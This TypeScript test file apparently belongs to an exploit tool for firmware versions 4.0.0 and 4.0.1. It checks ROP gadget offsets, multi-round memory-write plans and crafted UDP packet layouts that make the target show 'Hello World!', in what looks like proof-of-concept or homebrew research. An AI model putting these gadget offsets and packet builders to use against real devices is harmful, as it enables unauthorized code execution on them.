import * as assert from "node:assert/strict";
import { test } from "node:test";
import { buildApplicationErrorArg } from "../../../src/core/error_arg.ts";
import type { Logger } from "../../../src/core/logger.ts";
import type { UdpSocket } from "../../../src/core/udp.ts";
import { makeTestOptions } from "../../helpers/options.ts";
import { V400_PROFILE, V401_PROFILE } from "../../../src/versions/index.ts";
import { L3_SEQ, sendL3 } from "../../../src/versions/v400/exploit.ts";
import { buildN1SurvivableDisplayPacket, type V4DisplayN1Input } from "../../../src/versions/v400/packets.ts";
import { buildL3DisplayPayload, buildV4SurvivableDisplayPlan } from "../../../src/versions/v400/rop.ts";
import { buildV4SurvivableDisplayPlan as buildV401DisplayPlan } from "../../../src/versions/v401/rop.ts";

const BASE = 0x100000000n;
const S401 = BASE + 0x12a0000n;
const S400 = BASE + 0x12a1000n;

function expectN1Body(packet: Buffer, writes: Array<[number, bigint]>): void {
  assert.equal(packet.length, 0x517);
  assert.equal(packet[0], 1);
  assert.equal(packet.readUInt32BE(1), 0x512);
  const body = packet.subarray(5);
  const expected = Buffer.alloc(0x512);
  for (const [offset, value] of writes) {
    expected.writeBigUInt64LE(value, offset);
  }
  assert.deepEqual(body, expected);
}

function expectL3Body(actual: Buffer, version: number, chunks: Buffer[], includeDisplay: boolean): void {
  const count = chunks.length + (includeDisplay ? 1 : 0);
  const expected = Buffer.alloc(0x3fc);
  expected[0] = 0x20;
  expected[1] = 1;
  expected[2] = 0;
  expected.writeUInt32BE(version, 4);
  expected[8] = 2;
  expected[9] = 0;
  expected[10] = count;
  expected[11] = 249;
  chunks.forEach((chunk, i) => chunk.copy(expected, 0x0c + i * 0x48));
  assert.deepEqual(actual, expected);
}

test("v4 profile offsets carry agent313 clean-display gadgets", () => {
  assert.equal(V401_PROFILE.offsets.blockWrite32, 0x71d30);
  assert.equal(V401_PROFILE.offsets.callTrampoline, 0x11454);
  assert.equal(V401_PROFILE.offsets.writeGadget18, 0x7e70b8);
  assert.equal(V401_PROFILE.offsets.showErrorResult, 0x1b6351c);
  assert.equal(V400_PROFILE.offsets.blockWrite32, 0x71d28);
  assert.equal(V400_PROFILE.offsets.callTrampoline, 0x1144c);
  assert.equal(V400_PROFILE.offsets.writeGadget18, 0x7f7744);
  assert.equal(V400_PROFILE.offsets.showErrorResult, 0x1b6451c);
});

test("v4.0.1 Hello World display plan matches agent313 §2.4 golden vectors", () => {
  const plan = buildV4SurvivableDisplayPlan("Hello World!", BASE, V401_PROFILE);
  assert.equal(plan.scratchRelative, 0x12a0000n);
  assert.equal(plan.scratchAbs, S401);
  assert.equal(plan.chunks.length, 4);
  assert.equal(plan.totalRounds, 2);
  assert.deepEqual(
    plan.rounds.map((r) => r.kind),
    ["W3", "F1"]
  );

  const V = BASE + 0x12dde40n;
  const BLK32 = BASE + 0x71d30n;
  const TRAMP = BASE + 0x11454n;
  const SHOWAPP = BASE + 0x1b68770n;

  // Round 0: W3 version 0x1000, chunks [0, 0x0c, 0x18].
  const r0 = plan.rounds[0];
  assert.equal(r0.version, 0x1000);
  assert.equal(r0.seqOffset, 0n);
  assert.equal(r0.includeDisplay, false);
  assert.equal(r0.displayRecord, undefined);
  assert.deepEqual(r0.dests, [S401 - 0x30n, S401 - 0x24n, S401 - 0x18n]);
  expectN1Body(r0.n1, [
    [0x5e, V],
    [0x8e, BLK32],
    [0xee, S401 - 0x30n],
    [0xd6, V],
    [0x106, BLK32],
    [0x10e, 0xffffffffffffff30n],
    [0xfe, S401 - 0x24n],
    [0x14e, V],
    [0x17e, BLK32],
    [0x186, 0xffffffffffffff00n],
    [0x15e, S401 - 0x18n]
  ]);
  const arg = buildApplicationErrorArg("Hello World!").arg;
  const c0 = arg.subarray(0, 12);
  const c1 = arg.subarray(0x0c, 0x18);
  const c2 = arg.subarray(0x18, 0x24);
  assert.equal(c0.toString("hex"), "020100000000000001000000");
  assert.equal(c1.toString("hex"), "656e2d555300000048656c6c");
  assert.equal(c2.toString("hex"), "6f20576f726c642100000000");
  expectL3Body(r0.body, 0x1000, [c0, c1, c2], false);
  assert.equal(r0.payload.length, 0x42c);
  assert.equal(r0.payload.readUInt16BE(0x01), 0);
  assert.equal(r0.payload.readUInt16BE(0x13), 0x7777);
  assert.equal(r0.payload.readUInt16BE(0x19), 0x3fc);
  assert.equal(r0.payload.readUInt16BE(0x18 + 0x13), 0x1800);
  assert.deepEqual(r0.payload.subarray(0x30), r0.body);
  assert.equal(r0.l3Result.cleanDisplay, true);
  assert.equal(r0.l3Result.version, 0x1000);
  assert.equal(r0.l3Result.displayChunks, 3);
  assert.equal(r0.l3Result.displayCount, 3);
  assert.equal(r0.l3Result.includeDisplay, false);
  assert.equal(r0.l3Result.displayKind, "W3");
  assert.equal(r0.l3Result.displayRound, 0);
  assert.equal(r0.l3Result.displayTotalRounds, 2);

  // Round 1: F1 version 0x1001, chunk [0x814] = "Hello World!".
  const r1 = plan.rounds[1];
  assert.equal(r1.version, 0x1001);
  assert.equal(r1.seqOffset, 1n);
  assert.equal(r1.includeDisplay, true);
  assert.equal(r1.displayRecord, 1);
  assert.deepEqual(r1.dests, [S401 + 0x7e4n]);
  expectN1Body(r1.n1, [
    [0x5e, V],
    [0x8e, BLK32],
    [0x96, 0x20n],
    [0xfe, S401 + 0x7e4n],
    [0xd6, V],
    [0xe6, SHOWAPP],
    [0xee, S401],
    [0x106, TRAMP]
  ]);
  const cFull = arg.subarray(0x814, 0x814 + 12);
  assert.equal(cFull.toString("ascii"), "Hello World!");
  expectL3Body(r1.body, 0x1001, [cFull], true);
  assert.equal(r1.l3Result.displayChunks, 1);
  assert.equal(r1.l3Result.displayCount, 2);
  assert.equal(r1.l3Result.includeDisplay, true);
  assert.equal(r1.l3Result.displayKind, "F1");
  assert.equal(r1.l3Result.displayRound, 1);
  assert.equal(r1.l3Result.displayTotalRounds, 2);
});

test("v4.0.0 Hello World plan uses v4.0.0 V/BLK32/TRAMP/SHOWAPP/S offsets", () => {
  const plan = buildV4SurvivableDisplayPlan("Hello World!", BASE, V400_PROFILE);
  assert.equal(plan.scratchAbs, S400);
  const V = BASE + 0x12de2a0n;
  const BLK32 = BASE + 0x71d28n;
  const TRAMP = BASE + 0x1144cn;
  const SHOWAPP = BASE + 0x1b69770n;

  expectN1Body(plan.rounds[0].n1, [
    [0x5e, V],
    [0x8e, BLK32],
    [0xee, S400 - 0x30n],
    [0xd6, V],
    [0x106, BLK32],
    [0x10e, 0xffffffffffffff30n],
    [0xfe, S400 - 0x24n],
    [0x14e, V],
    [0x17e, BLK32],
    [0x186, 0xffffffffffffff00n],
    [0x15e, S400 - 0x18n]
  ]);
  expectN1Body(plan.rounds[1].n1, [
    [0x5e, V],
    [0x8e, BLK32],
    [0x96, 0x20n],
    [0xfe, S400 + 0x7e4n],
    [0xd6, V],
    [0xe6, SHOWAPP],
    [0xee, S400],
    [0x106, TRAMP]
  ]);
  // L-3 bodies are profile-independent for the same chunks/versions.
  const plan401 = buildV401DisplayPlan("Hello World!", BASE, V401_PROFILE);
  assert.deepEqual(plan.rounds[0].body, plan401.rounds[0].body);
  assert.deepEqual(plan.rounds[1].body, plan401.rounds[1].body);
});

test("v4 clean-display plan handles 36-byte max (W3+W3+F2), 1-char (W3+F0) and empty (F2)", () => {
  const max36 = buildV4SurvivableDisplayPlan("A".repeat(36), BASE, V401_PROFILE);
  assert.equal(max36.chunks.length, 8);
  assert.deepEqual(
    max36.chunks.map((c) => c.offset),
    [0, 0x0c, 0x18, 0x24, 0x30, 0x814, 0x820, 0x82c]
  );
  assert.deepEqual(
    max36.rounds.map((r) => r.kind),
    ["W3", "W3", "F2"]
  );
  assert.deepEqual(
    max36.rounds.map((r) => r.version),
    [0x1000, 0x1001, 0x1002]
  );
  assert.deepEqual(
    max36.rounds.map((r) => r.includeDisplay),
    [false, false, true]
  );
  assert.equal(max36.rounds[2].displayRecord, 2);
  assert.deepEqual(max36.rounds[2].dests, [S401 + 0x820n - 0x30n, S401 + 0x82cn - 0x30n]);
  assert.equal(max36.rounds[0].body[10], 3);
  assert.equal(max36.rounds[1].body[10], 3);
  assert.equal(max36.rounds[2].body[10], 3);
  assert.equal(max36.rounds[1].body.readUInt32BE(4), 0x1001);
  assert.equal(max36.rounds[2].body.readUInt32BE(4), 0x1002);

  const one = buildV4SurvivableDisplayPlan("A", BASE, V401_PROFILE);
  assert.equal(one.chunks.length, 3);
  assert.deepEqual(
    one.rounds.map((r) => r.kind),
    ["W3", "F0"]
  );
  assert.equal(one.rounds[1].version, 0x1001);
  assert.equal(one.rounds[1].includeDisplay, true);
  assert.equal(one.rounds[1].displayRecord, 0);
  expectN1Body(one.rounds[1].n1, [
    [0x5e, BASE + 0x12dde40n],
    [0x6e, BASE + 0x1b68770n],
    [0x76, S401],
    [0x8e, BASE + 0x11454n]
  ]);
  expectL3Body(one.rounds[1].body, 0x1001, [], true);

  const empty = buildV4SurvivableDisplayPlan("", BASE, V401_PROFILE);
  assert.equal(empty.chunks.length, 2);
  assert.deepEqual(
    empty.rounds.map((r) => r.kind),
    ["F2"]
  );
  assert.equal(empty.rounds.length, 1);
  assert.equal(empty.rounds[0].version, 0x1000);
  assert.equal(empty.rounds[0].displayRecord, 2);
  assert.deepEqual(empty.rounds[0].dests, [S401 - 0x30n, S401 - 0x24n]);
  expectN1Body(empty.rounds[0].n1, [
    [0x5e, BASE + 0x12dde40n],
    [0x8e, BASE + 0x71d30n],
    [0xee, S401 - 0x30n],
    [0xd6, BASE + 0x12dde40n],
    [0x106, BASE + 0x71d30n],
    [0x10e, 0xffffffffffffff30n],
    [0xfe, S401 - 0x24n],
    [0x14e, BASE + 0x12dde40n],
    [0x15e, BASE + 0x1b68770n],
    [0x166, S401],
    [0x17e, BASE + 0x11454n]
  ]);
  const arg = buildApplicationErrorArg("").arg;
  expectL3Body(empty.rounds[0].body, 0x1000, [arg.subarray(0, 12), arg.subarray(0x0c, 0x18)], true);
});

test("buildL3DisplayPayload enforces record/chunk bounds and record status zeroing", () => {
  const chunk = Buffer.alloc(12, 0xaa);
  const built = buildL3DisplayPayload({
    mainBase: BASE,
    profile: V401_PROFILE,
    chunks: [chunk, chunk, chunk],
    version: 0x1234,
    includeDisplay: false
  });
  assert.equal(built.body[10], 3);
  assert.equal(built.body[0x52], 0);
  assert.equal(built.body[0x9a], 0);
  assert.equal(built.body[0xe2], 0);
  assert.deepEqual(built.body.subarray(0x0c, 0x18), chunk);

  assert.throws(
    () =>
      buildL3DisplayPayload({
        mainBase: BASE,
        profile: V401_PROFILE,
        chunks: [chunk, chunk, chunk, chunk],
        version: 0x1000,
        includeDisplay: false
      }),
    /at most 3 writer chunks/
  );
  assert.throws(
    () =>
      buildL3DisplayPayload({
        mainBase: BASE,
        profile: V401_PROFILE,
        chunks: [Buffer.alloc(8)],
        version: 0x1000,
        includeDisplay: true
      }),
    /must be 12 bytes/
  );
  assert.throws(
    () =>
      buildL3DisplayPayload({
        mainBase: BASE,
        profile: V401_PROFILE,
        chunks: [],
        version: 0x1000,
        includeDisplay: false
      }),
    /must be 1\.\.3/
  );
  // Builder-taken input validation.
  assert.throws(
    () =>
      buildN1SurvivableDisplayPacket({
        mainBase: BASE,
        profile: V401_PROFILE,
        kind: "W3",
        scratchAbs: S401,
        dests: [1n, 2n]
      } satisfies V4DisplayN1Input),
    /requires 3 writer dests/
  );
});

test("sendL3 accepts custom display body, unique seq and logs round/body=0x3fc", async () => {
  const plan = buildV4SurvivableDisplayPlan("Hello World!", BASE, V401_PROFILE);
  const options = makeTestOptions(["--version", "4.0.1"]);
  const sent: Buffer[] = [];
  const fakeSocket = {
    sent,
    boundAddress: () => "127.0.0.1:45124",
    async send(data: Buffer): Promise<number> {
      sent.push(Buffer.from(data));
      return data.length;
    },
    async close(): Promise<void> {}
  };
  const infos: string[] = [];
  const logger: Logger = { info: (m) => infos.push(m), debug: () => {} };
  const seq = L3_SEQ + 1n;
  await sendL3(
    options,
    Buffer.alloc(16, 0x33),
    plan.rounds[1].l3Result,
    BASE,
    fakeSocket as unknown as UdpSocket,
    logger,
    V401_PROFILE,
    "[6/7]",
    seq,
    0
  );
  assert.equal(sent.length, 1);
  assert.equal(sent[0].length, 0x454);
  assert.equal(sent[0].readBigUInt64BE(0x0c), seq);
  assert.equal(sent[0][4], 2);
  assert.ok(infos.some((m) => /clean-display round 2\/2 \(F1\)/.test(m) && /body=0x3fc/.test(m) && /seq=0x/.test(m)));
});
